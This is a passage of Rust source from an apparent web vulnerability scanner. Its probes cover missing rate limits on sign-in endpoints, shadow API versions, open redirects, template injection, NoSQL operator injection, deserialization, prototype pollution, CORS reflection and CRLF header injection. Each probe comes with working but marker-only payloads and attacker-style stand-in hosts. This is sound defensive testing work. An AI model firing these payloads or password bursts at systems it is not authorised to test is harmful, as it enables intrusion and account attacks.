        asked.body.clear();
    }
    // Whether the request has everything it was recorded with a field for. The form is its body
    // where that has fields: a `returnUrl=` in the address of one is most often left blank.
    let complete = all_filled("", &asked.body)
        .or_else(|| all_filled(&burst_url, &asked.body))
        .unwrap_or(false);
    let has_password = fields_asked(&burst_url, &asked.body)
        .iter()
        .any(|(n, _)| is_credential_field(n));
    let is_form = !asked.body_type.eq_ignore_ascii_case("json");
    let is_own_token = |name: &str| {
        is_anti_forgery(name) || (is_form && has_password && is_token_beside_a_password(name))
    };
    // A crawl and a capture know the fields of a form and not their values, so its password or
    // code is made up. Only beside an account that is nobody's: a form with none takes the
    // account from the session, and twenty wrong passwords can lock that one.
    if names_nobody {
        for f in &mut asked.body {
            let tried = is_credential_field(&f.name) || is_code_field(&f.name);
            if tried && f.value.is_empty() && !is_own_token(&f.name) {
                f.value = typed_default(f.ty.as_deref()).to_string();
            }
        }
    }
    if !tries_something(&burst_url, &asked.body, acts) {
        if seen_once(seen, format!("nothing to try {host}")) {
            let _ = tx.send(json!({"type":"log","message": format!(
                "rate limit check on {host}: not run on {method} {}, nor on any other sign-in \
                 address where a request would try no password and no code, because one that \
                 tries nothing says nothing about a limit on tries", path_only(&ep.url)
            )}));
        }
        return None;
    }
    if !seen_once(seen, format!("{method} {host}{}", path_only(&ep.url))) {
        return None;
    }
    // The body in the endpoint's own encoding: a form handler that is sent JSON sees no
    // fields, and never counts an attempt.
    let body_owned = crate::race::baseline_body(&asked);
    const BURST: usize = 20;
    let mut first: Option<Shape> = None;
    // How often each wording was the answer.
    let mut wordings: HashMap<String, usize> = HashMap::new();
    let mut last = None;
    let mut alike = 0usize;
    // Whether the form has a token of its own, and whether that is blank.
    let mut tokens = every_field(&burst_url, &asked.body);
    tokens.retain(|(n, _)| is_own_token(n));
    let has_token = !tokens.is_empty();
    let blank_token = tokens.iter().any(|(_, v)| v.is_empty());
    for _ in 0..BURST {
        let body_ref = body_owned.as_ref().map(|(b, ct)| (b.as_str(), *ct));
        let Some(r) = probe::send(client, &method, &burst_url, body_ref).await else {
            last = None;
            continue;
        };
        // An OAuth endpoint says by name when it is the password it refuses.
        let of_the_password = r.status == 401 || r.body.contains("invalid_grant");
        // Told to wait, locked out, or never taken as an attempt at all (no such page, wrong
        // method or encoding, a server error). None of these is an attempt let through.
        if r.header("retry-after").is_some()
            || matches!(r.status, 403 | 404 | 405 | 410 | 415 | 423 | 429 | 500..)
            // Turned away for what is missing from it. With a form filled in, a 400 can be
            // the answer to a wrong password.
            || (!complete && matches!(r.status, 400 | 411 | 422) && !of_the_password)
        {
            return None;
        }
        // An application turns a form away for its token before it looks at the password: with a
        // 419 or a 400, and one sent with a blank token with a redirect or its own page as well.
        let of_the_form = r.status == 419 || (has_token && r.status == 400) || blank_token;
        if first.is_none() && of_the_form && !of_the_password {
            let _ = tx.send(json!({"type":"log","message": format!(
                "rate limit check on {host}: stopped on {method} {}, because its HTTP {} can be \
                 a refusal of the form for its anti-forgery token, which says nothing about a \
                 limit on tries", path_only(&ep.url), r.status
            )}));
            return None;
        }
        let shape = answer_shape(&r);
        let first = first.get_or_insert_with(|| shape.clone());
        if (shape.status, &shape.gist) != (first.status, &first.gist) {
            return None;
        }
        // Another wording is a limiter's once it comes back. One seen a single time is a token
        // that happened to hold no digit.
        let times = wordings.entry(shape.words.clone()).or_default();
        *times += 1;
        if *times > 1 && shape.words != first.words {
            return None;
        }
        last = Some(shape.words);
        alike += 1;
    }
    let first = first?;
    // Ending on silence is a limiter that drops the connection, and ending on a wording not
    // seen before may be one that has only just begun.
    let last = last?;
    if last != first.words && wordings[&first.words] > 1 {
        return None;
    }
    // Only flag when the burst clearly went through (avoid a target that was simply down).
    if alike < BURST * 3 / 4 {
        return None;
    }
    let status = first.status;
    Some(
        Finding::new(
            "plessor-inject",
            "no_rate_limit",
            "Missing rate limiting on a sensitive endpoint",
            "medium",
            &ep.url,
        )
        .method(&method)
        .location("endpoint")
        .describe(format!(
            "{BURST} requests were sent one after another to this authentication/account endpoint and the {alike} it answered all got the same answer (HTTP {status}), with no 429, no Retry-After and no lockout. Without rate limiting it is open to credential stuffing, OTP/2FA brute-force, and password-reset or signup flooding (OWASP API4: Unrestricted Resource Consumption)."
        ))
        .build(),
    )
}

// ---------------------------------------------------------------- improper inventory (API9)
/// A version token in a path: `/v1/`, `/v2/`, `/api/v3/...`. Captures the numeric version.
static VERSION_RE: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)/v(\d+)(?:/|$)").unwrap());

/// A version no API publishes: what a target answers for it is what it answers for any
/// path it does not route.
const NO_SUCH_VERSION: u32 = 98765;

/// Where the version's digits sit in the URL's path, and the version they name. The host
/// and the query are not looked at: `v2.example.com` and `?next=/v2/` version nothing.
fn path_version(url: &str) -> Option<(std::ops::Range<usize>, u32)> {
    let host = url.find("://").map_or(0, |i| i + 3);
    let start = host + url[host..].find(['/', '?', '#'])?;
    let path = url[start..].split(['?', '#']).next().unwrap_or("");
    let digits = VERSION_RE.captures(path)?.get(1)?;
    let version = digits.as_str().parse().ok()?;
    Some((start + digits.start()..start + digits.end(), version))
}

/// An answer reduced to what says whether two of them are the same answer: the status, and
/// the redirect target and body without what changes between two identical requests (numbers,
/// dates, long tokens) or names the version that was asked for.
///
/// A long run of letters is a word such as TOO_MANY_ATTEMPTS_TRY_LATER, which is the answer
/// itself, or a random token that happens to hold no digit. One answer does not say which, so
/// `words` keeps such runs and `gist` leaves them out: a word is there again when the same
/// request is sent again, and a token is not.
#[derive(Clone, PartialEq)]
struct Shape {
    status: u16,
    gist: String,
    words: String,
}

fn answer_shape(r: &Resp) -> Shape {
    static VERSION: LazyLock<Regex> = LazyLock::new(|| Regex::new(r"(?i)(?:/|%2f)v\d+").unwrap());
    static VARYING: LazyLock<Regex> =
        LazyLock::new(|| Regex::new(r"[A-Za-z0-9+/=_-]{16,}|\d+").unwrap());
    let said = format!("{}\n{}", r.location.as_deref().unwrap_or(""), r.body);
    let said = VERSION.replace_all(&said, "/v#");
    let words = VARYING.replace_all(&said, |m: &regex::Captures| {
        if m[0].bytes().any(|b| b.is_ascii_digit()) {
            "#".to_string()
        } else {
            m[0].to_string()
        }
    });
    Shape {
        status: r.status,
        gist: VARYING.replace_all(&said, "#").into_owned(),
        words: words.into_owned(),
    }
}

/// Shadow / retired API versions (OWASP API9). Given a versioned operation `/api/v2/users`, probe
/// the sibling versions (`v1`, `v3`, ...); one that answers as a route is an undocumented or
/// un-retired version - a common source of "the old endpoint skipped the new auth check".
///
/// What "answers as a route" means is the target's to say: a gateway that answers 401 or 403
/// before it routes, or an application that serves one page for every path, answers for versions
/// that do not exist. So the same path is asked first at a version that cannot exist, and a
/// sibling counts only when its answer is a different one, twice. Probed once per method and
/// path, and each live version of an API is reported once, not once per endpoint under it.
async fn probe_inventory(client: &Client, ep: &InjEndpoint, seen: &SeenSet) -> Vec<Value> {
    let mut out = Vec::new();
    let Some((digits, cur)) = path_version(&ep.url) else {
        return out;
    };
    let (before, after) = (&ep.url[..digits.start], &ep.url[digits.end..]);
    let method = ep.method.to_uppercase();
    // family key = method + path with the version blanked, so /v1/x and /v2/x share one probe.
    let route = after.split(['?', '#']).next().unwrap_or("");
    if !seen_once(seen, format!("{method} {before}#{route}")) {
        return out;
    }
    let at = |v: u32| format!("{before}{v}{after}");
    let missing = at(NO_SUCH_VERSION);
    let Some(control) = probe::send(client, &method, &missing, None).await else {
        return out;
    };
    let control = answer_shape(&control);
    // Probe versions 1..=cur+2 (skip the current one). Cap the span so a huge version number
    // does not explode the request count.
    let mut live = Vec::new();
    for v in (1..=cur.saturating_add(2).min(9)).filter(|v| *v != cur) {
        let Some(resp) = probe::send(client, &method, &at(v), None).await else {
            continue;
        };
        // Gone, throttled or unavailable: none of these says the version is there.
        if matches!(resp.status, 404 | 410 | 429 | 502 | 503 | 504) {
            continue;
        }
        let shape = answer_shape(&resp);
        if shape != control {
            live.push((v, shape));
        }
    }
    if live.is_empty() {
        return out;
    }
    // A target that no longer gives the control its first answer has changed how it answers
    // everything (a block, a page that varies), so the differences say nothing about versions.
    let Some(control_again) = probe::send(client, &method, &missing, None).await else {
        return out;
    };
    let control_again = answer_shape(&control_again);
    if (control_again.status, &control_again.gist) != (control.status, &control.gist) {
        return out;
    }
    for (v, shape) in live {
        // Asked again, so that a passing error or a token in the page is not taken for a
        // version. Under the control's own status the body is all that tells the two apart,
        // so it has to be the same body both times.
        let Some(again) = probe::send(client, &method, &at(v), None).await else {
            continue;
        };
        let again = answer_shape(&again);
        let status = shape.status;
        let told_apart = again.status == status
            && (status != control.status
                || (again.gist == shape.gist
                    && (shape.gist != control.gist
                        || (control.words == control_again.words
                            && again.words == shape.words
                            && shape.words != control.words))));
        if !told_apart {
            continue;
        }
        if !seen_once(seen, format!("live {before}{v}")) {
            continue;
        }
        out.push(
            Finding::new(
                "plessor-inject",
                "improper_inventory",
                "Undocumented / shadow API version",
                "medium",
                at(v),
            )
            .method(&method)
            .location("path")
            .describe(format!(
                "The operation is versioned `v{cur}`, but sibling version `v{v}` at this path answers too (HTTP {status}), and not the way this target answers for a version that does not exist (HTTP {}). Undocumented or un-retired versions frequently miss the auth, validation, or rate-limit fixes applied to the current version (OWASP API9: Improper Inventory Management).",
                control.status
            ))
            .build(),
        );
    }
    out
}

// ---------------------------------------------------------------- reflected XSS
// ---------------------------------------------------------------- open redirect
static REDIRECT_HINT: &[&str] = &[
    "redirect",
    "redirect_uri",
    "redirecturl",
    "redir",
    "url",
    "next",
    "return",
    "returnurl",
    "return_url",
    "returnto",
    "goto",
    "dest",
    "destination",
    "continue",
    "target",
    "callback",
    "forward",
    "to",
    "u",
    "r",
    "link",
    "out",
    "view",
    "page",
    "checkout_url",
    "success_url",
    "cancel_url",
    "back",
    "backurl",
    "origin",
    "path",
];
const REDIR_MARKER_HOST: &str = "cfx-redir.example";

/// Open redirect: a redirect-target param reflected into the `Location` of a 3xx pointing at an
/// attacker host. Needs the NO-REDIRECT client so we see the 3xx + Location instead of the followed
/// page. Scoped to redirect-looking params (or values that already look like a URL) to stay quiet.
async fn probe_open_redirect(client_nr: &Client, site: &Site) -> Option<Value> {
    if !matches!(site.loc, Loc::Query | Loc::BodyForm | Loc::BodyJson) {
        return None;
    }
    let name = site.param.to_lowercase();
    let hinted = hint_matches(&name, REDIRECT_HINT) || looks_like_url(&site.base_value);
    if !hinted {
        return None;
    }
    for payload in [
        format!("https://{REDIR_MARKER_HOST}/"),
        format!("//{REDIR_MARKER_HOST}/"),
        format!("https:/{REDIR_MARKER_HOST}/"),
        format!("/\\{REDIR_MARKER_HOST}/"),
    ] {
        let hit = |r: &Option<Resp>| {
            r.as_ref()
                .filter(|x| (300..400).contains(&x.status))
                .and_then(|x| x.location.as_deref())
                .and_then(redirect_host)
                .map(|h| h == REDIR_MARKER_HOST)
                .unwrap_or(false)
        };
        let r = send_site(client_nr, site, &payload).await;
        if hit(&r) {
            let again = send_site(client_nr, site, &payload).await;
            if hit(&again) {
                return Some(finding(
                    "open_redirect",
                    "Open redirect",
                    "medium",
                    site,
                    format!(
                        "A URL supplied in the {} was reflected into the `Location` header (a 3xx redirect to {REDIR_MARKER_HOST}), so the endpoint sends users to attacker-controlled destinations -- usable for phishing and for laundering OAuth/token flows.",
                        site.where_label()
                    ),
                ));
            }
        }
    }
    None
}

/// Destination host of a `Location` value, tolerating scheme-relative (`//h`), backslash (`/\h`),
/// and userinfo (`user@h`) tricks browsers still honour.
fn redirect_host(loc: &str) -> Option<String> {
    let s = loc.trim();
    let rest = s
        .strip_prefix("https://")
        .or_else(|| s.strip_prefix("http://"))
        .or_else(|| s.strip_prefix("//"))
        .or_else(|| s.strip_prefix("/\\"))
        .or_else(|| s.strip_prefix("\\\\"))?;
    let host = rest.split(['/', '?', '#', '\\']).next().unwrap_or("");
    let host = host.rsplit('@').next().unwrap_or(host); // strip userinfo
    let host = host.split(':').next().unwrap_or(host); // strip port
    (!host.is_empty()).then(|| host.to_lowercase())
}

// ---------------------------------------------------------------- SSTI
/// Server-side template injection: an arithmetic template expression that evaluates server-side.
/// Sandwiched in unique markers so the evaluated `49` cannot be a coincidental substring. Covers
/// Jinja2/Twig `{{ }}`, Freemarker / JSP-EL `${ }`, Ruby `#{ }`, ERB `<%= %>`, and Smarty `{ }`.
/// A client-side template engine that will compile `{{ }}` in the document.
///
/// Script filenames and the directives each engine puts in the markup, so a
/// page that bundles its framework rather than loading it from a CDN is still
/// recognised.
static CLIENT_TEMPLATE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)angular(?:\.min)?\.js|ng-app|ng-controller|vue(?:@[\d.]+|\.min)?\.js|new\s+Vue|createApp|v-html|x-data|x-init",
    )
    .unwrap()
});

/// Where that engine compiles. AngularJS bootstraps at the element carrying
/// `ng-app`; Vue and Alpine mount at the element they are given, which is
/// `#app` by convention and in every case measured here.
static TEMPLATE_SCOPE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"(?i)ng-app|ng-controller|id=["']app["']|#app"#).unwrap());

/// Client-side template injection: the expression comes back intact and
/// something in the page is going to evaluate it.
///
/// Costs no extra request. `probe_ssti` has already sent `{{7*7}}` and read
/// the answer, and the two classes are separated by that one response: an
/// expression that came back as `49` was evaluated on the server, and an
/// expression that came back verbatim was not evaluated by anyone *yet*.
///
/// Three conditions, and the third is what keeps it honest. The expression has
/// to survive raw, so the braces and the operator were not encoded. The page
/// has to load a template engine, so something exists that compiles `{{ }}`.
/// And the reflection has to sit inside that engine's scope, because an
/// expression outside the compiled region is inert text.
///
/// Measured against all 1040 of xssmaze's server-reaching endpoints: it fires
/// on 7, every one of them exploitable, and catches all 5 of the cases upstream
/// labels csti. The other two are a Vue page whose value reaches v-html and a
/// reflected-html case on a page with a template engine, so both are real and
/// land in `unmatched` under a neighbouring class rather than against
/// precision. None of the 27 precision controls fires, which is 1033 correct
/// refusals.
fn client_template_will_evaluate(body: &str, at: usize) -> bool {
    if !CLIENT_TEMPLATE.is_match(body) {
        return false;
    }
    // The scope marker has to come before the reflection, or the value landed
    // outside the region that gets compiled.
    TEMPLATE_SCOPE.find(body).is_some_and(|mm| mm.start() < at)
}

async fn probe_ssti(client: &Client, site: &Site) -> Option<Value> {
    let a = format!("cfxA{}", site.param.len() + 3);
    let b = format!("B{}cfx", site.url.len() % 97);
    let want = format!("{a}49{b}");
    let payloads = [
        format!("{a}{{{{7*7}}}}{b}"),
        format!("{a}${{7*7}}{b}"),
        format!("{a}#{{7*7}}{b}"),
        format!("{a}<%= 7*7 %>{b}"),
        format!("{a}{{7*7}}{b}"),
    ];
    for p in &payloads {
        // A payload whose request failed is one payload lost, not the whole
        // class. `?` here abandoned every remaining payload the moment one
        // request timed out, which is common the instant anything else on the
        // scan is issuing time-based probes.
        let Some(r) = send_site(client, site, p).await else {
            continue;
        };
        // Not evaluated here, and something in the page will evaluate it there.
        if !r.body.contains(&want) {
            if let Some(at) = r.body.find(p.as_str()) {
                if executes_in_browser(&r) && client_template_will_evaluate(&r.body, at) {
                    let Some(again) = send_site(client, site, p).await else {
                        continue;
                    };
                    if again
                        .body
                        .find(p.as_str())
                        .is_some_and(|a| client_template_will_evaluate(&again.body, a))
                    {
                        return Some(finding(
                            "csti",
                            "Client-side template injection",
                            "high",
                            site,
                            format!(
                                "A template expression injected into the {} was reflected into the page with its braces and operator intact, inside the scope of a client-side template engine the page loads. The server did not evaluate it, the browser will: `{p}` reaches the compiler as an expression rather than as text, which executes in the visitor's browser with the same reach as cross-site scripting.",
                                site.where_label()
                            ),
                        ));
                    }
                }
            }
        }
        if r.body.contains(&want) {
            let Some(again) = send_site(client, site, p).await else {
                continue;
            };
            if again.body.contains(&want) {
                return Some(finding(
                    "ssti",
                    "Server-side template injection",
                    "high",
                    site,
                    format!(
                        "A template expression injected into the {} was evaluated server-side (`7*7` rendered as `49` between our markers) -- server-side template injection, frequently escalatable to remote code execution.",
                        site.where_label()
                    ),
                ));
            }
        }
    }
    None
}

// ---------------------------------------------------------------- NoSQL injection
/// NoSQL operator injection on a JSON body field: replace the value with a MongoDB-style operator
/// object and look for a result-set change (a match-everything `$gt:""` vs a match-nothing high
/// sentinel). Confirmed by a reproducible boolean differential, so it does not fire on a field the
/// server simply ignores. JSON bodies only (that is where operator objects are interpreted).
/// A numeric input whose computed result has no floor.
///
/// See `tamper` for why the link is proved before it is tested. Costs nothing on
/// a parameter that is not numeric, and two requests on one that is but computes
/// nothing.
async fn probe_tampering(client: &Client, site: &Site, baseline: &Resp) -> Option<Value> {
    let v1 = numeric_base(site)?;
    // A second in-domain value. Doubling keeps it obviously legitimate: an
    // application asked for two of something instead of one has been asked a
    // question it expects.
    let v2 = if v1 == 0.0 { 2.0 } else { v1 * 2.0 };

    let a = crate::tamper::read(&baseline.body);
    let second = send_site(client, site, &fmt_num(v2)).await?;
    let b = crate::tamper::read(&second.body);
    let link = crate::tamper::find_link(&a, &b, v1, v2)?;
    let at_v1 = a.numbers[link.index];

    // The link has to be deterministic before anything is concluded from it.
    // Asking the same question twice and getting the same number is what
    // separates a computed total from a counter that happened to move.
    let again = send_site(client, site, &fmt_num(v1)).await?;
    let c = crate::tamper::read(&again.body);
    if c.skeleton != a.skeleton || c.numbers.len() != a.numbers.len() {
        return None;
    }
    if !crate::tamper::close(c.numbers[link.index], at_v1) {
        return None;
    }

    for (name, bad) in crate::tamper::out_of_domain(v1) {
        let Some(r) = send_site(client, site, &fmt_num(bad)).await else {
            continue;
        };
        // Refused is correct behaviour, and an error page is a refusal.
        if r.status >= 400 {
            continue;
        }
        let d = crate::tamper::read(&r.body);
        if d.skeleton != a.skeleton || d.numbers.len() != a.numbers.len() {
            continue;
        }
        let got = d.numbers[link.index];
        if !crate::tamper::followed_out(link.how, at_v1, v1, bad, got) {
            continue;
        }
        return Some(
            Finding::new(
                "plessor-tamper",
                "tampering",
                "Business logic: a computed value follows an out-of-domain input",
                "high",
                &site.url,
            )
            .method(&site.method)
            .param(&site.param)
            .location(site.where_token())
            .describe(format!(
                "`{}` is used in an arithmetic whose result the application then returns. Sending \
                 {} instead of {} moved a value in the response from {} to {}, the original value \
                 came back when the original input was re-sent, and then a {name} input ({}) \
                 produced {} - a result the application accepted with {}. The field is not the \
                 bug; the missing bound on what is done with it is. An attacker picks the number, \
                 so they pick the total, the credit or the quantity reserved. Enforce the domain \
                 where the arithmetic happens, server-side, and reject rather than clamp so the \
                 attempt is visible.",
                site.param,
                fmt_num(v2),
                fmt_num(v1),
                fmt_num(at_v1),
                fmt_num(b.numbers[link.index]),
                fmt_num(bad),
                fmt_num(got),
                r.status
            ))
            .with("input_baseline", json!(v1))
            .with("input_sent", json!(bad))
            .with("computed_baseline", json!(at_v1))
            .with("computed_result", json!(got))
            .with(
                "relation",
                json!(match link.how {
                    crate::tamper::Link::Scale => "scales with the input",
                    crate::tamper::Link::Offset => "offsets with the input",
                }),
            )
            .build(),
        );
    }
    None
}

/// Why the reflected SSRF oracle declined, when `PLESSOR_TRACE_SSRF` is set.
///
/// This oracle has four ways to say no and they mean completely different
/// things: nothing distinctive on the site root, a token that was already in
/// the baseline, a fetch that did not come back, and an endpoint that echoes
/// whatever it is handed. Debugging it without knowing which one fired means
/// re-deriving the whole chain by hand, which is an afternoon.
fn trace_ssrf(site: &Site, why: &str) {
    if std::env::var("PLESSOR_TRACE_SSRF").is_ok() {
        eprintln!(
            "plessor: ssrf declined {} `{}`: {why}",
            site.url, site.param
        );
    }
}

/// Ask the application to fetch one URL and hand back what it got.
///
/// The same request the SSRF oracle just proved works, pointed somewhere else.
/// Bounded by the same short deadline as the metadata walk: an address that does
/// not answer promptly is not worth a scan's time, and a long wait here is
/// usually the network dropping packets rather than a service thinking.
async fn fetch_through(client: &Client, site: &Site, url: &str) -> Option<Resp> {
    let (u, body) = site.render(url);
    tokio::time::timeout(
        crate::chain::CHAIN_TIMEOUT,
        probe::send(
            client,
            &site.method,
            &u,
            body.as_ref().map(|(b, c)| (b.as_str(), *c)),
        ),
    )
    .await
    .ok()
    .flatten()
}

/// The site's own value as a number, when the field is numeric.
///
/// Either it parses, or a spec declared it `integer`/`number` and the value is
/// a placeholder. A field that is not numeric has no arithmetic to abuse.
fn numeric_base(site: &Site) -> Option<f64> {
    if let Ok(n) = site.base_value.trim().parse::<f64>() {
        return n.is_finite().then_some(n);
    }
    let declared = site
        .body
        .iter()
        .find(|(k, _, _)| k == &site.param)
        .and_then(|(_, _, ty)| ty.as_deref())?;
    matches!(declared, "integer" | "number").then_some(1.0)
}

/// Render a number the way a form or a JSON body would carry it: no trailing
/// `.0` on a whole number, because `quantity=2.0` is a different request from
/// `quantity=2` to plenty of validators.
fn fmt_num(v: f64) -> String {
    if v.fract() == 0.0 && v.abs() < 1e15 {
        format!("{}", v as i64)
    } else {
        format!("{v}")
    }
}

/// Unsafe deserialization of a request parameter.
///
/// One request asks the question; a second one answers it. See `deserial` for
/// why this is an error-differential check rather than a gadget chain, and why
/// that is not a compromise.
async fn probe_deserialization(client: &Client, site: &Site) -> Option<Value> {
    let probe = send_site(client, site, crate::deserial::PROBE_VALUE).await?;
    let format = crate::deserial::accused(&probe.body)?;

    // A second invalid value, unlike the first. The parser has to complain
    // about both before "it stopped complaining" means anything: an endpoint
    // running a deserializer over something else entirely, which happened to
    // fall quiet on the one valid blob we sent, would otherwise read as a
    // finding.
    let alt = send_site(client, site, crate::deserial::PROBE_VALUE_ALT).await?;
    if !crate::deserial::still_complaining(format, &alt.body) {
        return None;
    }

    // The complaint alone would be a guess: some pages carry a parser's name in
    // a stack trace for reasons of their own, and only the baseline was checked
    // so far. Hand the deserializer something it CAN read, and if it stops
    // complaining then it really was reading our bytes.
    let mut candidates: Vec<(&str, &str)> = vec![("base64-encoded", format.valid_b64)];
    // The raw form only when the blob happens to be text. Java's and .NET's
    // headers are not, and pushing them through a String would send a different
    // sequence of bytes than the one the table describes - a probe that cannot
    // say what it sent is not a probe.
    if let Ok(raw) = std::str::from_utf8(format.valid_raw) {
        candidates.push(("raw", raw));
    }
    let mut confirmed_as = None;
    for (how, candidate) in candidates {
        let Some(r) = send_site(client, site, candidate).await else {
            continue;
        };
        if !crate::deserial::still_complaining(format, &r.body) {
            confirmed_as = Some(how);
            break;
        }
    }
    let how = confirmed_as?;

    Some(
        Finding::new(
            "plessor-deserial",
            "deserialization",
            format!("Unsafe deserialization ({})", format.label),
            "critical",
            &site.url,
        )
        .method(&site.method)
        .param(&site.param)
        .location(site.where_token())
        .describe(format!(
            "`{}` is passed to {} without being checked first. A value that is not a serialized \
             object made the deserializer itself complain in the response - text this scan never \
             sent - a second, differently shaped invalid value made it complain again, and a \
             minimal valid {how} object made the complaint stop. That is what shows the \
             application is parsing THESE bytes, rather than echoing a stack trace it always \
             shows or running a deserializer over something else. From here an attacker supplies an object graph instead of a value, and \
             the damage is decided by which classes the application's dependencies happen to \
             provide: at worst, code execution before any of your own logic runs. No gadget chain \
             was attempted and none is needed to fix it - deserializing untrusted input is the \
             bug. Carry the value in a format that describes data rather than objects (JSON with a \
             schema), or sign the blob and reject anything unsigned.",
            site.param, format.label
        ))
        .with("format", json!(format.name))
        .with("transport", json!(how))
        .build(),
    )
}

/// Server-side prototype pollution.
///
/// A JSON body carrying `__proto__` can write onto `Object.prototype` in a Node
/// application that merges request data into an object without guarding the
/// key. Every object created afterwards inherits what was written, which is how
/// it becomes privilege escalation, authentication bypass or remote code
/// execution, depending on what the application reads next.
///
/// OPT-IN, and never part of the default sweep. Every other probe here is
/// read-only: it sends a payload, reads the answer, and leaves the target as it
/// found it. This one does not. Polluting `Object.prototype` changes the
/// behaviour of the whole process for as long as it lives, and nothing outside
/// the process can undo it. Doing that to someone's service without being asked
/// would be indefensible, so it fires only when the caller names the class.
///
/// The oracle is a property that has no reason to exist. Write a random key
/// onto the prototype, then make an ordinary request and look for that key in
/// the answer. An application that hands back an object carrying a key we
/// invented is an application whose prototype we just wrote to. There is no
/// benign reading of that, which is what makes it confirmable without a
/// destructive payload.
async fn probe_proto_pollution(client: &Client, site: &Site, baseline: &Resp) -> Option<Value> {
    if site.loc != Loc::BodyJson {
        return None;
    }
    // A key no application has: if it comes back, we put it there.
    let marker = format!(
        "cfxpp{:x}{:x}",
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.subsec_nanos())
            .unwrap_or(0),
        site.url.len()
    );
    if baseline.body.contains(&marker) {
        return None;
    }

    // Both spellings. `__proto__` is the direct route; `constructor.prototype`
    // reaches the same object by a path that key-name filters routinely miss.
    for shape in [
        json!({ "__proto__": { marker.clone(): marker.clone() } }),
        json!({ "constructor": { "prototype": { marker.clone(): marker.clone() } } }),
    ] {
        // Top level, beside the real fields - not as the value of one of them.
        let Some(extra) = shape.as_object() else {
            continue;
        };
        let Some((body, ctype)) = site.render_body_json_with(extra) else {
            continue;
        };
        let _ = send(
            client,
            &site.method,
            &site.url,
            Some((body.as_str(), ctype)),
        )
        .await;

        // Now ask an ordinary question. If the answer carries our key, the
        // prototype every object inherits from is carrying it too.
        let after = send_site(client, site, &site.base_value).await;
        if !after
            .as_ref()
            .map(|r| r.body.contains(&marker))
            .unwrap_or(false)
        {
            continue;
        }
        let again = send_site(client, site, &site.base_value).await;
        if again.map(|r| r.body.contains(&marker)).unwrap_or(false) {
            return Some(finding(
                "proto_pollution",
                "Server-side prototype pollution",
                "high",
                site,
                format!(
                    "A key invented for this test was written through the {} onto the object \
                     prototype, and a later ordinary request came back carrying it. The \
                     application merges request data into an object without rejecting \
                     `__proto__` / `constructor.prototype`, so every object built afterwards \
                     inherits whatever an attacker writes. Depending on what the application \
                     reads next, that is authentication bypass, privilege escalation or remote \
                     code execution. Note: this test leaves the property set, and the process \
                     must be restarted to clear it.",
                    site.where_label()
                ),
            ));
        }
    }
    None
}

async fn probe_nosql(client: &Client, site: &Site, baseline: &Resp) -> Option<Value> {
    if site.loc != Loc::BodyJson {
        return None;
    }
    let hi = "\u{ffff}\u{ffff}\u{ffff}"; // sorts after almost any real value
    let asked = Conditions {
        plain: (json!({ "$gt": "" }), json!({ "$gt": hi })),
        negated: (json!({ "$lte": hi }), json!({ "$lte": "" })),
    };
    splits(client, site, &mut Normal::of(baseline, 32), &asked).await?;
    Some(finding(
        "nosqli",
        "NoSQL injection (operator injection)",
        "high",
        site,
        format!(
            "A MongoDB-style operator object injected into the JSON {} changed the result set (a match-all `$gt` vs a match-none sentinel, and the reverse with `$lte`), so the value is used unsanitised in a NoSQL query -- an authentication/authorization bypass or data-exfiltration vector.",
            site.where_label()
        ),
    ))
}

// ---------------------------------------------------------------- CORS misconfiguration
/// A request carrying an attacker `Origin` that the server reflects into `Access-Control-Allow-Origin`
/// while also allowing credentials means any site can read this endpoint's authenticated responses
/// cross-origin. Confirmed by reproducing the reflection. Endpoint-level, deduped per URL.
///
/// `*` is not a reflection, whether credentials are allowed or not: a browser refuses a
/// credentialed response that carries it, so no other site reads the authenticated answer.
async fn probe_cors(client: &Client, ep: &InjEndpoint, seen: &SeenSet) -> Option<Value> {
    if !seen_once(seen, ep.url.clone()) {
        return None;
    }
    let method = ep.method.to_uppercase();
    let evil = "https://cfx-cors.example".to_string();
    let hdrs = vec![("Origin".to_string(), evil.clone())];
    let reflects = |r: Option<Resp>| {
        r.is_some_and(|r| {
            r.header("access-control-allow-origin") == Some(evil.as_str())
                && r.header("access-control-allow-credentials")
                    .is_some_and(|v| v.eq_ignore_ascii_case("true"))
        })
    };
    // Require the reflection to reproduce before reporting (confirm-before-report).
    for _ in 0..2 {
        if !reflects(send_with(client, &method, &ep.url, None, &hdrs).await) {
            return None;
        }
    }
    Some(
        Finding::new(
            "plessor-inject",
            "cors",
            "CORS misconfiguration (credentialed cross-origin read)",
            "high",
            &ep.url,
        )
        .method(&method)
        .location("header")
        .describe(format!("The endpoint reflects an arbitrary request `Origin` into `Access-Control-Allow-Origin` (`{evil}`) while allowing credentials - so any attacker-controlled site can read this endpoint's authenticated cross-origin responses (account takeover / data theft)."))
        .build(),
    )
}

// ---------------------------------------------------------------- CRLF / header injection
/// A CR/LF injected into a value that the app copies into a response header lets an attacker inject
/// arbitrary headers (session fixation via Set-Cookie, cache poisoning, response splitting). Confirmed
/// by our own header materialising in the response - zero false positives.
async fn probe_crlf(client: &Client, site: &Site) -> Option<Value> {
    // Only URL-ish injection points: query/path/header (a body value is not copied into headers).
    if !matches!(site.loc, Loc::Query | Loc::Path | Loc::Header) {
        return None;
    }
    let marker = format!("cfxhi{}z{}", site.url.len(), site.param.len());
    let base = &site.base_value;
    // Raw CR/LF; set_param percent-encodes it (%0D%0A) on the wire, the app decodes it, and if it
    // writes the value into a header our injected `X-Cfx-Inj` header splits out. Try single and double
    // CRLF (the latter starts a new body, catching stricter parsers).
    // A RAW CR/LF is only worth sending where the application decodes the value
    // itself - a query or path parameter. In a request header it cannot work:
    // the server's own parser splits the header before the application ever
    // sees it, so the value the app copies into the response never contains the
    // CR/LF. reqwest refuses to build such a request at all (correctly - it
    // would be client-side smuggling), which produced 28 unsendable requests
    // per pass, invisible until the engine was made to say why a request
    // failed. Neither the raw sender nor any other client changes that: the
    // payload is unreachable by construction, not by client policy.
    //
    // The encoded form is the one that matters on a header site, and it sends
    // fine: the app decodes `%0d%0a` itself and writes the result into a
    // response header.
    let payloads: Vec<String> = if matches!(site.loc, Loc::Header) {
        vec![format!("{base}%0d%0aX-Cfx-Inj: {marker}")]
    } else {
        vec![
            format!("{base}\r\nX-Cfx-Inj: {marker}"),
            format!("{base}%0d%0aX-Cfx-Inj: {marker}"),
        ]
    };
    for pl in payloads {
        let hit = |r: &Option<Resp>| {
            r.as_ref()
                .and_then(|x| x.header("x-cfx-inj"))
